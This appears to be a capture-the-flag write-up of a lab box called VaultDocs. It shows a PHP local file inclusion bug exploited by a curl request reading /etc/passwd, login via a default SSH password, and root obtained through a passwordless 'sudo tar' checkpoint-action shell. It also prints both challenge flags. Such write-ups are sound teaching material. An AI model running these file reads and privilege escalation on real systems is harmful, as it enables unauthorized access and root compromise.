---
id: "EX-5CF463"
title: "VaultDocs 1 and 2"
date: "2026-10-09"
event: "KPMG CTF '26"
ctf: "KPMG CTF '26"
category: infra
field: infra
summary: "Different validation across request paths exposed a file-access boundary and amplified host-level risk."
tags: ["file-inclusion","input-validation","least-privilege"]
status: ended
draft: false
---


PHP app passes a `page` POST param straight into `file_get_contents()` with no sanitization → LFI. Used it to recon the box, found weak SSH creds, then a passwordless `sudo tar` rule → root.

## Recon
- App: VaultDocs portal, "Quick Access" docs loaded via hidden `page` POST param (`page=docs/about` etc).
- Checked DevTools → Network: requests are `POST /` with form field `page`.
- GET nav (`/?page=`) was sanitized; POST was not.

## Vuln: LFI
Source pulled via the bug itself (`page=/var/www/html/index.php`):

```php
$filepath = '/var/www/html/' . $page;
if (file_exists($filepath) && is_file($filepath)) {
    $content = file_get_contents($filepath);
} else if (file_exists($page) && is_file($page)) {
    $content = file_get_contents($page);
} else {
    $error = "Document not found";
}
```

No path filtering — absolute paths read directly.

PoC:
```bash
curl -X POST https://<target>/ -d "page=/etc/passwd"
```
→ leaked local user `vboxuser`.

Other reads via LFI:
- `/etc/apache2/apache2.conf` → DocumentRoot `/var/www/html`
- `/proc/self/maps` → confirmed mod_php, no separate backend
- `/proc/net/tcp` → only ports 80, 22 open
- `www-data` couldn't read into `/home/vboxuser/` (perms blocked `.ssh`, `.bash_history`) — LFI was recon only, no creds leaked here.

## Initial Access
SSH exposed, weak password:
```bash
ssh vboxuser@<host> -p <port>
# password: changeme
```

**Flag 1 (user):** `KPMG_CTF{brsGASDJXeQtgIHAGBslnmwYV9fp8WMXz5lwuft6tsw}` — `~/user.txt`

![Pasted image 20261009120357](/experiments/vault-kpmg-vaultdocs-infra-1-2/Pasted%20image%2020261009120357.png)

## Privesc
```bash
sudo -l
# (root) NOPASSWD: /bin/tar
```

GTFOBins tar trick:
```bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```
→ root shell.

**Flag 2 (root):** `KPMG_CTF{hTWmXeuJFmLjIHB2bJIELRxnamJhFgvqEXljj55BYgM}` — `/root/root.txt`


![Pasted image 20261009122128](/experiments/vault-kpmg-vaultdocs-infra-1-2/Pasted%20image%2020261009122128.png)
## Root Cause
- Unsanitized file path param → arbitrary file read
- Default SSH password (`changeme`)
- Passwordless sudo on `tar` (GTFOBins binary)

